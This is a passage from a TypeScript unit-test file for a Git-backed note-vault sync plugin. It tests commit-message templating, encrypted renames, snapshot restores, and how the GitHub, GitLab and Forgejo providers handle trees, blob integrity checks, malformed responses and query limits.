		it('b1a-N1: keeps `$` sequences in mapping labels literal', async () => {
			const pair = makeMapping({ label: "Cost $& $' $`" }, { branchMode: 'pull-request' });
			const provider = new MockProvider();
			let title = '';
			const original = provider.ensurePullRequest.bind(provider);
			provider.ensurePullRequest = (params) => {
				title = params.title;
				return original(params);
			};
			const vault = new MemoryVault();
			await vault.writeBinary('Notes/a.md', utf8ToBytes('a'));
			const run = makeRun(pair, provider, vault);
			run.set({
				...run.data(),
				settings: { ...run.data().settings, commitMessageTemplate: 'Sync {{mapping}}' },
			});
			await run.engine.executeSync(pair.mapping, pair.target);
			expect(provider.commitCalls[0]?.message).toBe("Sync Cost $& $' $`");
			expect(title).toBe("Vault sync: Cost $& $' $`");
		});

		it('b1a-N2: previews an encrypted rename with the path the blob was encrypted for', async () => {
			const pair = makeE2eePair();
			const provider = new MockProvider();
			const vault = new MemoryVault();
			await vault.writeBinary('Notes/old.md', utf8ToBytes('body'));
			const { engine } = makeRun(pair, provider, vault);
			await engine.executeSync(pair.mapping, pair.target);
			await vault.renameFile('Notes/old.md', 'Notes/new.md');
			const ctx = await engine.computeDryRun(pair.mapping, pair.target);
			const diff = await engine.previewOperationDiff(pair.mapping, pair.target, ctx, {
				kind: 'push-rename',
				path: 'new.md',
				previousPath: 'old.md',
				byteDelta: 0,
			});
			expect(diff.identical).toBe(true);
		});

		it('b1a-N3: restoring a revision stops the backup as soon as the plugin is unloaded', async () => {
			const pair = makeMapping();
			const provider = new MockProvider();
			provider.readFileAtCommit = () => Promise.resolve(utf8ToBytes('old revision'));
			const vault = new MemoryVault();
			await vault.writeBinary('Notes/a.md', utf8ToBytes('current'));
			let disposed = false;
			const read = vault.readBinary.bind(vault);
			vault.readBinary = (path) => {
				disposed = true;
				return read(path);
			};
			const engine = new GitWeaveSyncEngine({
				vault,
				getProvider: () => Promise.resolve(provider),
				getE2eePassphrase: () => Promise.resolve(null),
				getPersistedData: () => createDefaultPersistedData(),
				savePersistedData: () => Promise.resolve(),
				isDisposed: () => disposed,
			});
			await expect(engine.restoreNoteRevision(pair.mapping, pair.target, 'abcdef1', 'Notes/a.md')).rejects.toThrow(/unloaded/);
			expect(vault.listFilesUnder(BACKUP_ROOT_DIR)).toEqual([]);
		});

		it('b1a-N5: stops applying changes when the mapping is deleted during the sync', async () => {
			const pair = makeMapping();
			const provider = new MockProvider();
			await provider.seedRemoteFile('main', 'a.md', 'a');
			await provider.seedRemoteFile('main', 'b.md', 'b');
			const vault = new MemoryVault();
			await vault.ensureFolder('Notes');
			const run = makeRun(pair, provider, vault);
			const read = provider.readBlob.bind(provider);
			provider.readBlob = (o, r, sha) => {
				run.set({ ...run.data(), settings: { ...run.data().settings, mappings: [] } });
				return read(o, r, sha);
			};
			await run.engine.executeSync(pair.mapping, pair.target);
			expect(vault.fileExists('Notes/b.md')).toBe(false);
		});

		it('b1c-1: restore removes an issue note that had to be written under another name', async () => {
			const vault = new MemoryVault();
			await vault.ensureFolder('Notes');
			const snapDir = await createPreApplySnapshot(vault, 'issues', 'Notes', ['issue-7.md'], '2026-12-25T00:00:00Z');
			await vault.writeBinary('Notes/issue-7.md', utf8ToBytes('someone else'));
			await vault.writeBinary('Notes/issue-7-2.md', utf8ToBytes('issue'));
			await recordSnapshotWrittenFile(vault, snapDir, 'issue-7-2.md', await gitBlobSha1Hex(utf8ToBytes('issue')), undefined, true);
			await restoreSnapshot(vault, snapDir, 'Notes');
			expect(vault.fileExists('Notes/issue-7-2.md')).toBe(false);
			expect(bytesToUtf8(await vault.readBinary('Notes/issue-7.md'))).toBe('someone else');
		});
	});

	describe('providers', () => {
		const options = (apiBaseUrl: string, transport: (req: RequestUrlParam) => Promise<RequestUrlResponse>) => ({
			apiBaseUrl,
			token: 'tok',
			sleep: noSleep,
			transport,
		});
		const github = (transport: (req: RequestUrlParam) => Promise<RequestUrlResponse>) =>
			new GitHubProvider(options('https://api.github.com', transport));
		const gitlab = (transport: (req: RequestUrlParam) => Promise<RequestUrlResponse>) =>
			new GitLabProvider(options('https://gitlab.com/api/v4', transport));
		const forgejo = (transport: (req: RequestUrlParam) => Promise<RequestUrlResponse>) =>
			new ForgejoProvider(options('https://git.example.com/api/v1', transport));
		const batch = (overrides: Partial<AtomicCommitRequest>): AtomicCommitRequest => ({
			owner: 'o',
			repo: 'r',
			baseBranch: 'main',
			targetBranch: 'main',
			createBranchIfMissing: false,
			baseCommitSha: 'c1',
			baseTreeSha: 't1',
			message: 'msg',
			changes: [{ operation: 'create', path: 'a.md', content: utf8ToBytes('a') }],
			...overrides,
		});

		it('c-L1: GitHub never creates a tree without a base tree on an existing branch', async () => {
			const calls: string[] = [];
			const provider = github((req) => {
				calls.push(`${req.method} ${req.url}`);
				return Promise.resolve(jsonResponse(201, { sha: 'x' }));
			});
			await expect(provider.commitAtomicBatch(batch({ baseTreeSha: null }))).rejects.toThrow(/Missing base tree SHA/);
			expect(calls).toEqual([]);
		});

		it('c-L2: GitHub keeps the executable bit on the first commit of an empty repository', async () => {
			const run = async (changes: AtomicCommitRequest['changes']) => {
				const puts: string[] = [];
				let tree: Array<{ path: string; mode: string }> = [];
				const provider = github((req) => {
					if (req.method === 'PUT') {
						puts.push(decodeURIComponent(req.url.split('/contents/')[1] ?? ''));
						return Promise.resolve(jsonResponse(201, { commit: { sha: 'c0', tree: { sha: 't0' } } }));
					}
					if (req.url.endsWith('/git/trees')) {
						tree = parseJsonBody(req.body).tree as typeof tree;
						return Promise.resolve(jsonResponse(201, { sha: 't1' }));
					}
					if (req.url.includes('/git/ref/heads/main')) {
						return Promise.resolve(jsonResponse(200, { ref: 'refs/heads/main', object: { sha: 'c0', type: 'commit' } }));
					}
					return Promise.resolve(jsonResponse(201, { sha: 'c1' }));
				});
				await provider.commitAtomicBatch(batch({ baseCommitSha: null, baseTreeSha: null, changes }));
				return { puts, tree: tree.map(({ path, mode }) => `${mode} ${path}`) };
			};
			const script = { operation: 'create' as const, path: 'run.sh', content: utf8ToBytes('#!'), mode: '100755' as const };
			const note = { operation: 'create' as const, path: 'a.md', content: utf8ToBytes('a') };
			expect(await run([script, note])).toEqual({ puts: ['a.md'], tree: ['100755 run.sh'] });
			expect(await run([script])).toEqual({ puts: ['run.sh'], tree: ['100755 run.sh'] });
			expect(await run([note])).toEqual({ puts: ['a.md'], tree: [] });
		});

		it('c-L3: GitHub and Forgejo reject blobs whose content does not match the requested SHA', async () => {
			const goodSha = await gitBlobSha1Hex(utf8ToBytes('good'));
			const answer = (text: string) => () =>
				Promise.resolve(
					jsonResponse(200, { sha: goodSha, size: 4, encoding: 'base64', content: Buffer.from(text).toString('base64') }),
				);
			for (const make of [github, forgejo]) {
				await expect(make(answer('evil')).readBlob('o', 'r', goodSha)).rejects.toThrow(/integrity check failed/);
				expect(bytesToUtf8(await make(answer('good')).readBlob('o', 'r', goodSha))).toBe('good');
			}
		});

		it('c-L4: a 200 response that is not a list is an error, a missing branch is an empty list', async () => {
			const malformed = () => Promise.resolve(jsonResponse(200, { message: 'proxy error' }));
			const missing = () => Promise.resolve(jsonResponse(404, { message: 'Not Found' }));
			for (const make of [github, gitlab, forgejo]) {
				await expect(make(malformed).listRecentBranchCommits('o', 'r', 'main')).rejects.toThrow(/malformed commit list/);
				await expect(make(malformed).listIssuesPage('o', 'r')).rejects.toThrow(/malformed issue list/);
				expect(await make(missing).listRecentBranchCommits('o', 'r', 'main')).toEqual([]);
			}
		});

		it('c-L5: GitLab refuses a short namespace name when more matches exist than were read', async () => {
			const urls: string[] = [];
			const make = (nextPage: string, namespaces: unknown) =>
				gitlab((req) => {
					urls.push(req.url);
					if (req.url.endsWith('/user')) return Promise.resolve(jsonResponse(200, { username: 'me' }));
					if (req.url.includes('/namespaces')) {
						return Promise.resolve(jsonResponse(200, namespaces, { 'x-next-page': nextPage }));
					}
					return Promise.resolve(
						jsonResponse(201, { path: 'n', path_with_namespace: 'a/notes/n', visibility: 'private', namespace: { full_path: 'a/notes' } }),
					);
				});
			const page = [{ id: 5, path: 'notes', full_path: 'a/notes' }];
			await expect(make('2', page).createRepository({ name: 'n', owner: 'notes' })).rejects.toThrow(/full group path/);
			await expect(make('', { error: 'x' }).createRepository({ name: 'n', owner: 'notes' })).rejects.toThrow(/malformed/);
			expect((await make('', page).createRepository({ name: 'n', owner: 'notes' })).owner).toBe('a/notes');
			expect((await make('2', page).createRepository({ name: 'n', owner: 'a/notes' })).owner).toBe('a/notes');
			expect(urls.some((u) => u.includes('per_page=100'))).toBe(true);
		});

		it('c-N1: limits that are not whole numbers never reach the query string', async () => {
			const urls: string[] = [];
			const empty = (req: RequestUrlParam) => {
				urls.push(req.url);
				return Promise.resolve(jsonResponse(200, []));
			};
			for (const limit of [Number.NaN, 20.5, Number.POSITIVE_INFINITY]) {
				for (const make of [github, gitlab, forgejo]) {
					await make(empty).listRecentBranchCommits('o', 'r', 'main', { limit });
					await make(empty).listIssuesPage('o', 'r', 'open', limit);
					await make(empty).listFileHistory('o', 'r', 'main', 'a.md', limit);
				}
			}
			expect(urls.length).toBeGreaterThanOrEqual(27);
			expect(urls.filter((u) => /NaN|Infinity|(per_page|limit)=\d+\.\d/.test(u))).toEqual([]);
		});
	});
});
